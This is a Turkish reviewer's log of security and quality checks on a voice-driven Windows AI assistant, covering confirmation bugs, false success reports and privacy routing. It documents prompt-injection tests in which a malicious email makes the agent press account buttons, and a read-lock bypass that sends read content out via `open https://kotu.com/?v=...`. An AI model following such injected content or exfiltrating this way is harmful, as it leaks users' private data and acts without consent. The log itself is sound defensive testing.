# REVIEW (kontrolcü yazar; en yeni hüküm en üstte)

## 2026-12-22 (3. tur, 2) — Hüküm: Z1, Z2, Z3 KABUL. Sürüm: **VERİLEBİLİR** (deneme)

Kapsam: 79d59d6. Kanıt: pytest **1087 passed**; Z cümleleri ve 9 akış sahte modelle yeniden çalıştırıldı. **"Daha zeki" etkisi gerçek modelle ölçülmedi**; mikrofon ve bu sürüm Windows'ta denenmedi.
- Z1: önceki hükümdeki bozuk cümleler artık aynen işleniyor ("hayır gelemem yaz", "hayır düğmesine bas", "yanlış cevapları göster", "yok olan dosyayı bul"); gerçek düzeltmeler çalışıyor.
- Z2: "ben dur dersem durdur" ve "annem gel deyince gittim yaz" öğrenilmiyor; sondaki "yap" düşmüyor; "google aç" ezilemiyor. "... ara" ile biten karşılığın öğretilebilmesi UYGUN: kısayolun asıl kullanımı.
- Z3: "hayır durdur hepsini" zamanlayıcıyı da durduruyor, dur öğretilemiyor, EKSİK plan önbelleğe girmiyor, "krom jant" değişmiyor, anahtarsız "bir de tarkan ara" kural yoluna dönüyor.

Kalan küçük hatalar (L2): "siri deyince çıkan pencereyi kapat" ve "google'da siri deyince ne olur ara" hâlâ öğretme sayılıyor (ekranda "Öğrendim" görünür, "... sözünü unut" ile silinir); "hayır kutusunu seç", "hayır diyen mesajı aç" kesiliyor; "abime yutup aç dedim yaz" metni değişiyor; anahtarsız "bir de tarkan ara" "bir de tarkan" diye aranıyor.

## 2026-12-22 (3. tur, 1) — Hüküm: DÜZELT. Bu değişiklikler: **VERİLMESİN** (Z1, Z2). Son commit b9933eb hâlâ verilebilir. Döngü yeniden açık.

Kapsam: commit edilmemiş duzelt.py ve pipeline/planner/providers/api değişiklikleri. Kanıt: pytest **1073 passed**; ayrıca 39 cümle ve 14 akış sahte modelle denendi. Gerçek model, mikrofon, Windows denenmedi; "daha zeki" iddiası ÖLÇÜLMEDİ.

### ENGELLEYENLER (yeni, denendi)
- **Z1. "hayır/yok/yanlış" ile başlayan normal cümle kesiliyor** (önceki istek varsa): "hayır gelemem yaz" -> "gelemem" yazılıyor; "hayır düğmesine bas" -> "düğmesi" aranıyor (eskiden doğru: "hayır"); "yanlış cevapları göster" -> "cevapları göster"; "yok olan dosyayı bul" -> "olan dosyayı bul".
- **Z2. "deyince/dersem" geçen istek yapılmayıp kalıcı öğrenme sanılıyor:** "youtube'u aç sonra ben dur dersem durdur", "annem gel deyince gittim yaz", "siri deyince çıkan pencereyi kapat". Sondaki "yap" da düşüyor ("... işlem yap" -> "... işlem").

### ÖNEMLİ (engellemez)
- Z3. "dur" yolu: "hayır durdur hepsini" ve "kes artık deyince dur" ile öğrenilen söz "Durduruldu" diyor ama hiçbir şeyi durdurmuyor (zamanlayıcı 1 -> 1). Düz "durdur hepsini" durduruyor.
- Yanlış plan önbelleği (eski hata): model `done` yazmazsa, kontrol EKSİK dese bile plan kaydediliyor ve aynı cümlede yeniden çalışıyor.
- fix_heard: "krom jant ara" -> "chrome jant ara"; "abime yutup aç dedim yaz" ve "panoya kopyala krom elementi" metinleri değişiyor.
- Anahtarsız "bir de tarkan ara" artık çalışmıyor (kural yolu bırakılıyor, yedek yok).

### Tutanlar
Öğrenilen söz onayı aşmıyor (sil, pencere kapatma soruldu), parola öğrenilmiyor, "bu sayfayı oku" kilidi sürüyor. Groq 429 -> NVIDIA geçişinde önceki istekler NVIDIA'ya gitmedi. "Hayır mesajı gönderme" yasağı metinde korunuyor.

## 2026-12-22 (2. gece, 6) — Hüküm: M1 KABUL. Sürüm: **VERİLEBİLİR** (deneme sürümü)

Kapsam: 2bae1f6. Kanıt: pytest **1049 passed**; 20 senaryo sahte model/arka uçla çalıştırıldı. safety.py değişmedi.
- Adım çalışmadan `done`: uzun, kısa, ekranlı ve yalnız eğiten sağlayıcılı istekte artık "failed" ve anlaşılır mesaj. Kural yolu, saat cevabı, "birinci" seçimi ve aç-ve-oku etkilenmedi.
- Kontrol 429 alırsa "sonucu kontrol edemedim", EKSİK'ten sonra devam edilirse "ikinci kez kontrol edemedim" deniyor.

### SKYDIVE SEVİYESİ: DUR (gece döngüsü için)
Anlamı: bu ortamda testle kanıtlanabilen tüm CHECKLIST maddeleri kabul edildi. "Skydive kadar iyi" ya da "cümleleri anlıyor" demek DEĞİLDİR.
**Gerçek modelle ölçülmedi.** Testler cümlenin modele ulaştığını ve modelin yazdığı adımların doğru, güvenli işlendiğini gösterir; modelin doğru adımı yazacağını göstermez.

DENENMEYENLER:
1. Gerçek Groq/Gemini/NVIDIA cevapları, model adlarının hesapta açık olması, gerçek kota.
2. Gerçek mikrofon: nefes birleştirme süreleri, 0,5 sn onay payı, sınıf gürültüsü.
3. Gerçek Windows: HUD, düğme bulma, arama kutusu tanıma, pencere değişimi, UAC.
4. .bat dosyaları ve Kur.bat kurulumu; canlı siteler; görsel modelle tıklama.

BİLİNEN SINIRLAR (kullanıcıya söylenmeli):
- Yalnız NVIDIA/Gemini anahtarı varken ya da kontrol modeli beklenmedik cevap verince yarım iş hâlâ düz "Yaptım" diyebilir.
- Soru ekrandayken odadaki başka birinin "tamam"ı onaylar; uyandırma sözüyle konuşurken çevredeki sözler 12 sn'ye kadar komuta eklenebilir.
- "X"/"Çıkış" düğmesi ve ctrl+shift+w, "kapatma" yasağından kaçar.

SABAH KULLANICI: eski `.env` anahtarlarını yeni klasöre taşır, `KUS_VISION=0` satırını siler, Kontrol.bat ve Anlama-Testi.bat çıktısını yapıştırır. Puan ya da Windows hatası yeni iş olur ve döngü yeniden açılır.

## 2026-12-22 (2. gece, 5) — Hüküm: L1 KABUL. Sürüm: **VERİLEBİLİR** (deneme). DUR için tek engel: M1

Kapsam: b6c8ca1. Kanıt: pytest **1042 passed**; önceki hükmün 1-6. madde cümleleri ve 12 yeni senaryo yeniden çalıştırıldı (sahte model/arka uç). **Gerçek model, mikrofon, Windows ve .bat dosyaları denenmedi.** safety.py değişmedi; yeni onay ya da kilit deliği bulmadım.

- L1 (a)-(f) ölçütleri sağlandı: EKSİK sonrası boş `done` artık "Tam bitiremedim, kalan: ..."; istenen arama, reklam kapatma ve "Geçmişi silme" sayfası engellenmiyor; "Yolla"/"İlet"/"Satın al" yasağa takılıyor; "kapat düğmesine" bölünmüyor; kurtarılan adım bitiyor, yalnız bakılan parça bitmiyor; biçim hatası bir kez düzelttiriliyor, güvenlik reddi yine bitiriyor. Çağrı sayıları 5 senaryoda değişmedi (2, 2, 4, 0, 0).

### ENGEL (M1)
**Hiçbir şey yapmadan "Yaptım."** Model ilk cevabında yalnızca `done` yazarsa sonuç "ok / Yaptım.", çalışan adım 0 (uzun, kısa ve yalnız-NVIDIA/Gemini durumlarının üçünde de denendi). Anlamayan modelin en olağan cevabı bu olabilir ve kullanıcının asıl şikâyetine denk düşer. Yeni değil: bu gecenin ilk denetiminde çıktısını gördüm ama hata diye yazmadım.

### Engellemeyen sınırlar (L2)
- EKSİK sonrası ALAKASIZ bir başarılı iş (örn. kaydırma) yine "Yaptım" dedirtiyor; ikinci kontrol, ek çağrı olmasın diye yok.
- Kontrol çağrısı 429 alırsa ya da "TAMAM/EKSİK" dışında cevap verirse ve model parça işareti yazmadıysa yarım iş "Yaptım" sayılıyor.
- Yasaktan kaçanlar: "X"/"Çıkış" düğmesi, `ctrl+shift+w`, "yorum yapma" ve "tuşuna basma" cümleleri.

## 2026-12-22 (2. gece, 4) — Hüküm: K1, K2 KABUL; N6 KISMEN. Sürüm: **VERİLEBİLİR** (deneme sürümü, bilinen hatalarla)

Kapsam: 37ec60f. Kanıt: pytest **1029 passed**; paketten açılan kopyada da 1029 passed. Denemeler gerçek kod, sahte model/arka uç ile. **Gerçek model, mikrofon ve Windows ile ölçülmedi.** safety.py değişmedi.
Neden verilebilir: bildiğim onay/kilit deliği kalmadı; kalanlar yanlış "Yaptım", boşuna durma ve eksik yetenek. Kullanıcıya L1 hataları açıkça söylenmeli.

### Tutanlar
- **Aç-ve-oku kilidi:** seçim, look, read ve answer yolları kapalı; listeden sonra yeni adres açılmıyor. Kalan pay: `list_controls` ile `read` arasında "Kabul et"/"Hesabı kapat" düğmesine onaysız basılabiliyor (denendi). Normal kipte de bu adlar onaysız olduğundan yeni bir delik değil; L2.
- **Onay payı:** sorudan 0,1 ve 0,45 sn sonra başlayan söz ve kısmi metinsiz söz reddediliyor, 0,55 sn geçiyor. F9'suz erken "evet" sessizce düşüyor, HUD "tekrar söyle" demiyor (koddan; K2'nin bu parçası yarım).
- **submit_search:** araya adım girince onay istiyor (test_parts).
- **Çağrı sayısı:** 5 senaryoda N6 öncesiyle aynı (2, 2, 4, 0, 0). **MAX_CALLS=10 KABUL:** en kötü senaryo 10'da durdu. Bu, HTTP isteği değil çağrı sayısı: hata/429'da her çağrı birkaç model deneyebilir; tek kötü istek dakikalık kotayı bitirebilir.
- **Paket:** zip 135 dosya, .env ve gerçek anahtar yok, src depo ile aynı; anahtarsız --anlama-testi anlaşılır mesajla kod 1, --kontrol çalışıyor. .bat dosyaları ve Kur.bat Windows'ta denenmedi.

### DÜZELT (L1, hepsi çalıştırıldı)
1. **Yanlış "Yaptım" sürüyor.** Kontrol "EKSİK 3: ilk videoya tıklanmadı" dedi, model yalnızca `done` yazdı, sonuç "ok / Yaptım: sayfayı açma". N6 (e) ölçütü sağlanmıyor.
2. **Kullanıcının istediği işi engelleyen yasaklar:** "mesajı gönderme sonra google'da hava durumu ara" -> submit_search "gönder" sayılıp iş bitiyor; "sekmeyi kapatma ama reklamı kapatıp devam et" -> reklam kapatılmıyor; "geçmişi silme, sadece göster" -> "Geçmişi silme" sayfasına girilmiyor; "dosya gönderme ve alma sayfasını aç" -> gereksiz "gönder" yasağı.
3. **Kaçan yasaklar:** "Yolla", "İlet" düğmesi (onay da sorulmadı), "sesi kapat" düğmesi, `yt mute`; cümlede "yollama", "satın alma", "yorum yapma", "tuşuna basma", "gönderme önce bana göster". Satın alma/gönder/sil adları yine onay istiyor.
4. **Yanıltıcı parçalar:** "ekrandaki kapat düğmesine bas" -> "ekrandaki kapat" | "düğmesine bas"; "sağdaki oynat butonuna tıkla" aynı; "en iyi yaz tatili yerlerini ara" -> "...en iyi yaz" | "tatili yerlerini ara"; "arama kutusuna yaz barış manço sonra ara" -> metin yanlış parçada. 20 cümlemin 5'i böyle; özgün cümle de gittiği için etkisi bilinmiyor.
5. **Yanlış "3/4":** bir adım ilk seferde başarısız olup kurtarılınca parça "kalan" görünüyor; tersine yalnızca `list_controls` yapılan parça "bitti" sayılıyor.
6. **İstemde olmayan yetenekler:** `volume`, `tab`, `zoom`, `yt` modele hiç öğretilmemiş. Uzun cümledeki "sesi kıs" ya da "yeni sekme" için model fiili tahmin etmek zorunda; `volume down` (sayısız) yazarsa BÜTÜN iş "Atlandı" ile bitiyor. Benim H4 listemde `tab close`u doğru plan saymam HATAYDI: geçersiz komut, test de şimdi yanlışlıkla DOĞRU sayıyor.

DUR YAZILMADI: N6 (e) sağlanmıyor ve 6. madde uzun cümle hedefinin parçası. L1 bitince, yeni delik yoksa DUR yazılabilir.

## 2026-12-22 (2. gece, 3) — Hüküm: DÜZELT. Sürüm: **VERİLMESİN** (tek engel K1)

Kapsam: 0dd94a0 (H1-H5, N3). İnceleme sırasında gelen e9fe580 yalnızca paketleme dosyaları ekliyor, src aynı; paket kurulumu denenmedi. Kanıt: pytest **989 passed**. Kırma denemeleri gerçek kod, sahte model/arka uç ile. **Gerçek model, mikrofon ve Windows ile ölçülmedi.** safety.py değişmedi.
Kısa yol: K1 yetişmezse `opens_then_reads` her zaman False dönsün (aç-ve-oku kapanır, eski kilit geri gelir) ve testler yeşil kalsın; o zaman sürüm VERİLEBİLİR.

### ENGEL: aç-ve-oku kilidi üç yoldan deliniyor (N3 ile yeni geldi; hepsi çalıştırıldı)
Cümle: "gmail'i aç gelen kutusundaki ilk maili oku". Hiçbirinde onay sorulmadı.
1. **Seçim kilidi kaldırıyor.** İki kez belirsiz ad -> "birinci" -> `_choose` `_read_only=False` yapıyor. Sayfa okunduktan sonra `type_native merhaba` ve `open https://kotu.com/?v=...` ÇALIŞTI. Okunan içerik adresle dışarı taşınabilir.
2. **look okuma sayılmıyor.** `_look` listeyi doğrudan dispatcher'dan alıyor, `_page_read` False kalıyor; görsel model ekranı gördükten sonra `open https://kotu.com/...` ÇALIŞTI.
3. **Okuduktan sonra tıklama serbest.** `click_name` ile "Kabul et", "Onayla", "Takip et", "Yayınla", "Hesabı kapat" ve `click`/`click_nth` çalıştı: riskli ad listesi bunları tanımıyor. Kötü bir e-posta kendi düğmesine bastırabilir.
Tutanlar: okumadan sonra open/search/launch, yazma, key, submit_search, pano, social ve "Gönder" engellendi.
Sınır: sahte model kötü adımı yazacak biçimde ayarlandı; gerçek modelin kanıp kanmayacağı bilinmiyor. Kilit zaten modele güvenmemek için var.

### H1: kapandı, küçük pay kaldı
Bekletilen söz artık onay sayılmıyor; sorudan önce başlayan "evet" reddediliyor; soru açıkken yeni komut soruyu onaylamıyor. Kalan: başlangıç, ilk KISMİ metnin geldiği an sayılıyor. Kısmi metin gecikir ya da hiç gelmezse sorudan hemen önce başlayan "evet" kabul ediliyor (denendi). Eski ve süren risk: soru ekrandayken başkasının "tamam"ı da onaylıyor (denendi). İkisi K2'de.
### H2: kapandı
Başlat, form alanları, komut kutuları, KeePass ve bilinmeyen exe onaysız Enter alamıyor; preflight ile basış arasında pencere/kutu değişirse basılmıyor. "Araya adım girmemiş" iddiası yalnızca native adımlar için doğru: araya `click`, `open`, `type` (Chrome) ya da `wait` girince sahte arka uçta Enter yine onaysız basıldı. Gerçekte kutu kimliği büyük olasılıkla değişir ve onaya düşer, denenmedi. K2.
### H3: kapandı, README yanlış
F9 cümlesine başkası eklenemiyor, süre sınırı ve riskli devamda iptal çalışıyor. **"kapat"ı riskli saymama kararı UYGUN:** pencere kapatma onaylı; `close_tab` onaysız ama geri açılabilir. Ancak README "yaklaşık 1 saniye içindeki söz" diyor; her yeni söz pencereyi uzatıyor: 5 sn'lik sınıf konuşmasının dört cümlesi de komuta eklendi (üst sınır 12 sn). "Kuş bakışı" + başkasının "hepsini sil"i de riskli söz süzgecinden geçmiyor (silme yine onay ister).
### H4: yeterince adil, kullanıcı çalıştırabilir
Önceki 8 doğru plan DOĞRU, yarım wikipedia YANLIŞ. Test tek tur ölçtüğü için önce siteyi açıp `list_controls`/`read` yazan geçerli planlar bazı sorularda hâlâ "eksik adım"; adında "haber" geçmeyen haber sitesi ve "baris+manco" da öyle. Puan alt sınırdır; çıktıda modelin cevabı yazdığı için elle düzeltilebilir. K2.
### H5: kapandı
Ekran değişince tıklamıyor, konum yazıyor, kontrol yalnızca eğitmeyen sağlayıcıda, metin iki kez yazılmıyor. Koddan görülen, denenmeyen: `choice_state` iki kez de None dönerse "değişmedi" sayılır; yazıyla "ikinci" denirse ön plan HUD olabilir ve hep "ekran değişti" çıkabilir.

DUR YAZILMADI: K1, K2, N6 açık.

## 2026-12-22 (2. gece, 2) — Hüküm: DÜZELT. İki onay açığı var; kullanıcıya bu sürüm verilmesin.

Kapsam: ea1fd8f (N1-N5, N7) ve inceleme sırasında gelen 7c23a18 (N8). Kanıt: pytest **959 passed** (7c23a18). Kırma denemeleri gerçek kod + sahte model/arka uç ile yapıldı. **Gerçek model, mikrofon ve Windows ile ölçülmedi.** safety.py/confirm.py değişmedi; açıklar onların ETRAFINDAN dolaşan yeni yollarda.

### KRİTİK (ikisi de yeni)
1. **Sorulmamış soruya onay (N7).** UtteranceJoiner cümleyi 0,3-1,8 sn (F9 basılıyken daha uzun) bekletiyor. Bekleyen "tamam", arada çıkan onay sorusuna CEVAP sayılıyor. Denendi: "tamam" söylendi, 0,1 sn sonra "Mesaj gönderilecek" sorusu açıldı, sonuç **True**. Kullanıcı soruyu görmeden gönderme/silme onaylanabilir.
2. **submit_search dar değil.** Ad denetimi "ara" sözcüğüne bakıyor, uygulamaya hiç bakmıyor. Onaysız Enter'a basılan denemeler:
   - Windows Başlat araması ("Arama kutusu", SearchHost.exe) içine "powershell": Enter ilk sonucu ÇALIŞTIRIR. `launch powershell` ise yasak; `win+s` onaysız olduğundan yol baştan sona açık. (Enter'a basıldığı sahte arka uçta görüldü; Windows'un sonucu açması genel bilgi, burada denenmedi.)
   - "Ara sınav notu", "Ara toplam", "Ara ver", "Arama nedeni": arama kutusu değil, FORM alanı; Enter formu gönderebilir.
   - "Komut ara", "Run command or search", "Reply or search", "Chat with AI or search", KeePass "Search" da geçiyor.
   Tutan korumalar: parola alanı, adres çubuğu, "mesaj" adı, odağın başka kutuya geçmesi, ikinci basış.
   KARAR: fikir uygun (kullanıcı gereksiz onay istemiyor) ama bu hâliyle KALDIRILSIN: H2 kabul edilene dek submit_search ONAY istesin.

### ÖNEMLİ
3. DUR düğmesi/Esc bekleyen cümleyi silmiyor (`stop_all` yalnızca `app.stop()`; koddan okundu, bekleyen cümlenin sonradan gönderildiği denendi). Sesli "dur" siliyor.
4. Başkasının sözü komuta ekleniyor: "arama kutusuna kedi yaz" + 0,2 sn sonra başka biri "ali o dosyayı sil" -> tek istek. Yalnız "kuş bakışı" deyince 6 sn içindeki ilk konuşan kabul ediliyor. MAX_SECONDS `add()`'i sınırlamıyor: sürekli konuşmada komut hiç gönderilmiyor (21 parça birikti). Sınıf için ciddi.
5. N8: soru sorulduktan sonra pencere değişirse "ikinci" YENİ penceredeki düğmeye basıyor (denendi). Aynı adlı düğmelerde "#1/#2" hangisinin nerede olduğunu söylemiyor.
6. İş sonu kontrolü eğiten sağlayıcıya düşerse kanıt göremeyip EKSİK diyebiliyor; metin kutuya İKİNCİ kez yazıldı (denendi).
7. Salt okuma: "ekranıma bak oradan ayarlar simgesini bul ve tıkla" ve "gmail'i aç gelen kutusundaki ilk maili oku" hâlâ reddediliyor. Test, ilkini `lock=True` diye sabitlemiş; benim N3 ölçütüm bunun tersiydi. "Ayarlar" adı zaten click_name'de onay ister, kilit gereksiz.
8. withheld yanlış alarmı: "youtube'u aç videoyu tam ekranda oynat sonra ekranı kaydır" yalnız Gemini ile iki adımı yapıp "failed / Groq gerekli" dedi. `_LOOK_FIRST` ekrana bakma isteği ile "tam ekranda/ekranı kaydır"ı ayırmıyor.
9. Ayrıştırıcı: "Open the first button:" gibi açıklama satırı `open` komutu sanılıp işi "denied" ile bitiriyor (büyük olasılıkla eskiden de öyleydi, karşılaştırmadım).

### Sağlam çıkanlar
- **Anlama:** 30 yeni uzun cümlenin 29'u modele gitti, 1'i salt okuma kilidinde (madde 7); kuralda yarım çalışan yok. 15 yeni diktenin 15'i yerelde aynen kaldı; anahtarsız dikte çalışıyor. Modelin doğru planladığını GÖSTERMEZ.
- **Sızıntı:** 9 senaryoda (ilk ekran listesi, verify, bozuk satır, belirsiz ad, 429 ile sağlayıcı değişimi dahil) ekran işareti eğiten sağlayıcıya gitmedi.
- Bozuk satır, belirsiz ad ve look sonrası iş artık sürüyor; yalnız eğiten sağlayıcıda yanlış "Yaptım" yok.

### --anlama-testi adil değil (N4)
İşlem yapmıyor, doğru. Ama DOĞRU planları yanlış sayıyor: `click_name İletişim` (`"İ".lower()` birleşik nokta bırakıyor, `replace` sonra geliyor; model ekrandaki adı aynen yazınca kaybediyor), `GİRİŞ YAP`/`BARIŞ`, tek adımda `open .../results?search_query=barış+manço` (istemin kendisi bunu öğretiyor), trendyol arama adresi, `key ctrl+w`, `tab close`, `key ctrl+r`. Tersi de var: "wikipedia'ya git atatürk ara" için yalnızca wikipedia'yı açmak DOĞRU sayılıyor. Hangi modelin cevapladığı yazılmıyor; Groq düşerse NVIDIA/Gemini'nin puanı karışıyor. **Kullanıcıya şimdi çalıştırtılmasın**, puan yanıltır. 20 vaka yeterli, 30 şartını kaldırdım.

DUR YAZILMADI: H1-H5, N3 ve N6 açık.

## 2026-12-22 (2. gece, 1) — Hüküm: eddd4ee KABUL, 12d8a59 DÜZELT. Önceki DUR GEÇERSİZ.

Kanıt: pytest **893 passed** (12d8a59). Ayrıca 30 uzun komut + 14 dikte cümlesi gerçek `route()+misread()+suspicious()` içinden, 20'ye yakın senaryo gerçek Pipeline+Planner ile (model ve yürütücü SAHTE) çalıştırıldı. Etiketleri ben verdim, küme bilerek zor: oranlar kullanım oranı değildir. **Gerçek modelle ölçülmedi.**

### Kontrolcünün kendi hataları (düzeltme)
- "gece 9" DUR hükmü erkendi: test_anlama yaklaşık 45 kısa cümleyle "anlama"yı kabul etmişti; uzun cümle hiç denenmemişti.
- "gece 4"te B işini, adaylar planlayıcıya gözlem olarak döner diye kabul ettim. Doğru değil: `click_name` belirsizse iş hemen biter, planlayıcı ikinci kez çağrılmaz (A5; doğrulandı, model çağrısı 1).
- "Ekran yalnızca eğitimde kullanmayana gider" onaylarım NVIDIA'nın yanlış trains=False işaretine dayanıyordu. O sürümlerde NVIDIA anahtarı olan kullanıcının ekran/sayfa içeriği NVIDIA'ya gidebilirdi. Şimdi düzeldi.
- README'de "abartı yok" dedim; "en fazla sekiz tur" satırı o gün de yanlıştı ve hâlâ duruyor.

### eddd4ee (modeller, gizlilik, 429): KABUL
- Sızıntı: gözlem/sekme/pencere/hata metnine işaret koyup yalnızca eğiten sağlayıcıyla plan, yeniden plan, verify, seçili metin ve görsel yolunu çalıştırdım: 5 senaryoda işaret modele GİTMEDİ, görüntü hiç gitmedi. Koddan: vision, research ve bridge zinciri `trains_on_data is False` ile süzüyor. Açık yol bulmadım.
- Kalan sınır: bu sağlayıcılar kullanıcının cümlesini görür. misread yüzünden eskiden yerelde kalan bazı DİKTE metinleri artık onlara da gidiyor (aşağıda). Parola/kart içeren cümle modele gitmeden reddediliyor (denendi).
- 429 beklerken "Dur" anında kesiyor (denendi). safety.py ve confirm.py değişmedi.
- Doğrulanmayan: model adlarının hesapta açık olduğu, qwen3.8-27b'nin görüntü kabul ettiği, Cerebras'ın veri koşulu.

### 12d8a59 (misread): DÜZELT
1. **Kullanıcının cümlesi hâlâ bozuk.** "ekranımı izle oradan arama kutusuna tıkla kedi videoları yaz" ("ve" YOK) kural yolunda kalıyor, cümlenin tamamı ekrana yazılıyor. `swallowed` yalnızca bağlaç/virgül varsa bölüyor; konuşma tanımada ikisi de garanti değil. DONE.md'deki "gerçek hata" yalnızca "ve"li biçimde kapandı.
2. **Kaçanlar:** 30 uzun komutun 18'i modele gitti, 8'i kuralda kaldı (7'si yanlış; "youtube'a git kedi videoları ara" doğru), 4'ü salt okumaya kilitlendi. Yani 11/30 daha model denenmeden kayıp. Eylem listesi "tıklayıp/yazıp" biçimlerini tanımıyor.
3. **Yanlış alarm:** 14 diktenin 4'ü misread yüzünden modele gidiyor ("yaz yarın görüşürüz, kendine iyi bak"; "yaz bu akşam film izle ve dinlen"; "yaz ali kapıyı aç, ayşe ışığı kapat dedi"; "yaz önce soğanı doğra sonra tencereye ekle").
4. **Gerileme:** anahtar yoksa ya da model düşmüşse bu dikteler artık HİÇ yazılmıyor ("Model şu an yok"). Eskiden çalışıyordu.

### Eski ama kullanıcının şikâyetini açıklayan hatalar (hepsi çalıştırılarak doğrulandı)
- **Salt okuma kilidi:** cümlede "bul/oku/çevir" geçerse tıklama yasak. "ekranıma bak oradan ayarlar simgesini bul ve tıkla" → "Salt okuma modunda bu işleme izin verilmedi".
- **Yanlış "Yaptım":** (a) yalnızca eğiten sağlayıcı varken tek `list_controls` sonrası "ok/Yaptım"; (b) model `2) type_native kedi` yazınca satır sessizce düşüyor, iş yine "Yaptım"; (c) `look` bitince kalan plan atılıyor, verify çağrılmıyor, yine "Yaptım".
- **Yarım iş:** "aşağı kaydır ve üçüncü videoya tıkla" yalnızca kaydırıyor; "ilk videoyu geç ikinci videoyu aç" BİRİNCİYİ açıyor.
- **Gereksiz onay:** `key enter` her zaman onay ister, istemdeki örnek ise "yaz ve ara" için Enter öğretiyor. KARAR: Enter onayı KALIR (sohbette mesaj gönderir); istem "Ara" düğmesini (onaysız) öğretsin. "Ödev/Silgi" adlarının riskli sayılması safety.py işidir: gece değiştirilmez, kullanıcıya sorulur.

### Adaylar için karar
(a) alt hedef: EVET, N6. (b) öğe listesini baştan verme: EVET, N5; yalnızca eğitmeyen sağlayıcıya. (c) --anlama-testi: EVET, N4; gerçek modeli ölçmenin tek yolu. (d) "bir/iki" seçimi: EVET, N8; önce N2 belirsizliği planlayıcıya döndürsün. Önlerine N1-N3 geçti: cümle modele ulaşmıyor ya da yanlış "Yaptım" deniyorsa a-d işe yaramaz. RESEARCH TUR 3 kullanıldı; A1-A3, A5-A7 ve A9'u örneklerle yeniden doğruladım, 80 cümlelik ölçümü ve A4'ü (ses) yeniden çalıştırmadım.

DUR YAZILMADI. Koşul: CHECKLIST "Uzun cümle anlama" testli olacak ve hüküm "gerçek modelle ölçülmedi" sınırını (ya da kullanıcının N4 puanını) açıkça yazacak.

## 2026-12-21 (gece 9) — Hüküm: KABUL (F2 + G README)

Kanıt: `python3 -m pytest -q` -> **867 passed** (e62f982, benim çalıştırdığım). Kaynak değişikliği yalnızca context.py (+test); safety.py değişmedi.
- F2: `_repeatable` token'lı/gizli `open` adresini ve ctrl+v, shift+insert, ctrl+shift+v, win+v tuşlarını tekrar listesine almıyor; `test_last_turn_skips_token_urls_and_paste_keys` hem reddi hem zararsız `open https://x.com/` kabulünü kanıtlıyor. DONE'daki önceki yanlış iddia düzelmiş.
- G README iddiaları koda/teste karşı: bağlam (RAM, son 5, token'lı adres yok, kapatma onaylı) = context.py + testler; özet (TTS bağlı DEĞİL) = summary.py, sesli okuma kodda yok; doğrulama "uygulama açma ve pencere odaklama; web adresi açmada doğrulama yok" = verify.py yorumu ve `expectation` (open için beklenti bilinçli kaldırılmış); kurtarma (yalnız bekle/kaydır, UAC'de durur) = recovery.py; kontrol seçimi (belirsizde tıklamaz, sesle seçme yok) = controls.py + B2 açık olarak yazılmış; profiller (key/click, dizin yolu) = profiles.py; tur sınırı 8/12 ve 3 kez tekrarda durma = pipeline.py; 867 test sayısı = çalıştırdığım sayı. Abartı bulunamadı; "denenmedi" listesi dürüst (gerçek Windows, mikrofon/ses modeli, Edge/Chrome penceresi, gerçek anahtarla model, canlı siteler, HUD şeffaflığı).

### SKYDIVE SEVİYESİ: DUR — GEÇERSİZ (22 Aralık'ta geri alındı, en üstteki hükme bak)

Gerekçe: CHECKLIST'te gerçek makine gerektirmeyen tüm maddeler kanıtlı [x] (HUD tasarımı, agent döngüsü, araştırma+prompt, anlama, güvenlik, iş sonu özeti, README). Kalan iki madde bu ortamda kanıtlanamaz ve "KULLANICI SABAH DENER" olarak DUR dışı bırakıldı (gece 8 kararı).
GERÇEK MAKİNEDE DENENMEYENLER (sabah kullanıcı denemeli; "çalışıyor" DEMİYORUZ):
1. HUD'ın Windows'ta çizimi: şeffaflık (-transparentcolor), sürükleme, yazı kutusu, DUR/Esc, ONAYLA/REDDET.
2. Gerçek mikrofon + seda ses modeli + F9/uyandırma ve tanıma doğruluğu.
3. Gerçek model anahtarlarıyla planlayıcı/araştırma/prompt yazma; canlı internet araştırması.
4. Gerçek Chrome/Edge köprüsü ve web paneli penceresi; sekme/pencere durumunun doğrulama için gerçek verisi.
5. UIA (pywinauto) yolu: aday toplama (`resolve`), ön plan exe adı (profiller), UAC/güvenlik penceresi başlıkla tespiti, `window_close`.
6. Ekran görme modunun (görsel model) "şuna tıkla" kabiliyeti.
Bilinen eksikler (yapılmadı, kod/README'de belirtilmiş): UIA Invoke/Toggle deseni ve sesle seçim (B2), sesli geri bildirim TTS ve earcon (H), serbest cümle içinde "onu" çözümü.
Sabah kullanıcı denemesinde çıkan hatalar yeni BACKLOG işi olur; döngü o zaman yeniden başlatılır.

## 2026-12-21 (gece 8) — Hüküm: KABUL (BACKLOG F: bağlam çözümü) + 1 DÜZELT (F2) + DUR ŞARTI KARARI

Kanıt: `python3 -m pytest -q` -> **866 passed** (c141339; 859 eski + 7 yeni, yani eski testler bozulmadı). safety.py değişmedi.
- Bellek boşken: `resolve` ASK metni döndürüyor, pipeline `notes`'a yazıp "failed" dönüyor; model çağrısı yok, `_step` yok (test_empty_memory_asks_and_does_nothing).
- "onu kapat": `focus_window` + `window_close`; window_close safety.py'de onaylı fiil, test reddedilince kapatılmadığını gösteriyor.
- Çözümün normal cümleleri bozmaması: yalnızca sabit cümle kümesi (CLOSE/REOPEN/REPEAT, tam eşleşme) çözülüyor; "onu ara" gibi serbest cümleler dokunulmadan router/planlayıcıya gidiyor.
- "aynısını yap": içerik taşıyan fiil (type, pano, not) REPEATABLE'da yok ve karışık turda tamamen tekrarlanmaz (test: yazılan metin tekrarlanmaz); çözülen her komut `_step` güvenlik hattından geçer.
- DÜZELT (F2, küçük): `note()` token'lı/parola içeren adresleri varlık listesine almıyor (testli) AMA `set_last_turn` argümanlara BAKMIYOR: `open https://x.com/?token=...` REPEATABLE olduğundan `last_turn`'a girer (yalnızca RAM, ve tekrar edilirken yine `check()`'ten geçer, yani güvenlik açığı değil) fakat DONE'daki "token'lı adres HİÇ saklanmaz" iddiası bu yol için YANLIŞ. Düzelt: set_last_turn'de `secret_reason` + _TOKENS denetimi, tek test. Ayrıca REPEATABLE'daki `key` ctrl+v gibi içerik yapıştıran kombinasyonları tekrarlayabilir; ctrl+v/shift+insert hariç tutulmalı (aynı test).
- Kalan işlerin değerlendirmesi: G (README) GERÇEKTEN açık: README HUD, --kontrol ve dürüst sınırlar bölümlerini içeriyor ama verify, recovery, profiles, context, summary, controls modüllerini ve "aynısını yap/onu kapat", profil dizini (%LOCALAPPDATA%\KusBakisi\profiller), KUS_IZ=0 kullanımını anlatmıyor; sınırlar bölümünde "~808 test" eski. H (earcon) yararlı ama DUR şartı DEĞİL (CHECKLIST'te yok).
